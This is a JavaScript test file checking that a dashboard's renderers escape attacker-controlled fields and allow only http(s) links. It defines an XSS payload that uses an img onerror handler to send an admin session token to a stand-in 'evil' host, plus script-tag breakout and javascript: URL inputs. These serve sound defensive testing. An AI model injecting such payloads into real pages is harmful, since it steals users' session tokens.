// CONDUCTOR-G04: the dashboard rendered work-item, Jira, Gail and validation
// fields into innerHTML unescaped.  These tests feed attacker-shaped values
// through the dashboard renderers and assert that no markup survives.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const source = readFileSync(new URL('../assets/dashboard-render.js', import.meta.url), 'utf8');
const context = vm.createContext({ URL });
vm.runInContext(source, context, { filename: 'dashboard-render.js' });
const render = context.ConductorRender;

const PAYLOAD = '<img src=x onerror="fetch(`//evil/`+sessionStorage.conductor_admin_token)">';
const ATTRIBUTE_BREAKOUT = '"><script>alert(1)</script>';

function assertInert(markup) {
  const text = String(markup);
  assert.doesNotMatch(text, /<img/i, 'image tag injected');
  assert.doesNotMatch(text, /<script/i, 'script tag injected');
  assert.doesNotMatch(text, /"><script/i, 'attribute breakout');
  assert.doesNotMatch(text, /href="javascript:/i, 'javascript: link');
  assert.match(text, /&lt;/, 'payload is rendered as escaped text');
}

test('html template escapes interpolations and keeps nested fragments', () => {
  const nested = render.html`<b>${PAYLOAD}</b>`;
  const markup = render.html`<div title="${ATTRIBUTE_BREAKOUT}">${nested}${[PAYLOAD, render.raw('<i>ok</i>')]}</div>`;
  assertInert(markup);
  assert.match(String(markup), /<b>&lt;img/);
  assert.match(String(markup), /<i>ok<\/i>/);
});

test('work item rows escape title, summary, tags, dependencies and ids', () => {
  const markup = render.workItemRowsHtml([{
    id: ATTRIBUTE_BREAKOUT,
    title: PAYLOAD,
    summary: PAYLOAD,
    tags: [PAYLOAD],
    validated_stages: [PAYLOAD],
    depends_on: [PAYLOAD],
    status: 'planned',
    delivery_stage: 'development',
    rollout_strategy: 'direct',
    priority: PAYLOAD,
    progress_pct: 0,
    target_service: PAYLOAD,
    last_execution_id: PAYLOAD,
  }], null);
  assertInert(markup);
  assert.match(String(markup), /data-id="&quot;&gt;&lt;script&gt;/);
});

test('services escape names, URLs and capabilities', () => {
  assertInert(render.servicesHtml([{
    display_name: PAYLOAD,
    kind: PAYLOAD,
    role_name: PAYLOAD,
    health: PAYLOAD,
    deployment_environment: PAYLOAD,
    public_url: PAYLOAD,
    internal_url: PAYLOAD,
    repo_path: PAYLOAD,
    dependencies: [PAYLOAD],
    capabilities: [PAYLOAD],
  }]));
});

test('Gail advisory JSON is escaped inside <pre>', () => {
  assertInert(render.cyclesHtml([{
    summary: PAYLOAD,
    finished_at: new Date().toISOString(),
    status: PAYLOAD,
    source_services: [PAYLOAD],
    gail_response: { text: PAYLOAD },
  }]));
});

test('traceability escapes Jira titles, finding text and validation stdout', () => {
  const markup = render.traceabilityHtml({
    work_item: { title: PAYLOAD, summary: PAYLOAD, status: PAYLOAD },
    finding: { title: PAYLOAD, summary: PAYLOAD, severity: PAYLOAD, category: PAYLOAD, finding_key: PAYLOAD },
    links: [
      { system: PAYLOAD, reference_type: PAYLOAD, reference_key: PAYLOAD, title: PAYLOAD, status: PAYLOAD, url: 'javascript:alert(1)' },
      { system: 'jira', reference_type: 'issue', reference_key: 'NM-1', title: 'ok', url: 'https://jira.example/browse/NM-1' },
    ],
    executions: [{ delivery_stage: PAYLOAD, rollout_strategy: PAYLOAD, status: PAYLOAD }],
    independent_validation: { summary: PAYLOAD, commands: [{ stdout: PAYLOAD }] },
  });
  assertInert(markup);
  assert.match(String(markup), /href="https:\/\/jira\.example\/browse\/NM-1"/);
  assert.match(String(markup), /rel="noopener noreferrer"/);
});

test('summary cards and message blocks escape server text', () => {
  assertInert(render.summaryCardsHtml({ latest_cycle: { summary: PAYLOAD }, findings_by_severity: { [PAYLOAD]: 1 } }));
  assertInert(render.messageBlockHtml('Traceability unavailable', PAYLOAD));
  assertInert(render.estateGraphHtml({ node_totals: { [PAYLOAD]: 2 }, relationship_totals: { [PAYLOAD]: 1 } }));
});

test('only http(s) URLs become links', () => {
  assert.equal(render.safeHttpUrl('javascript:alert(1)'), '');
  assert.equal(render.safeHttpUrl('data:text/html,<script>'), '');
  assert.equal(render.safeHttpUrl('https://user:pass@example.org/'), '');
  assert.equal(render.safeHttpUrl('https://example.org/a'), 'https://example.org/a');
});
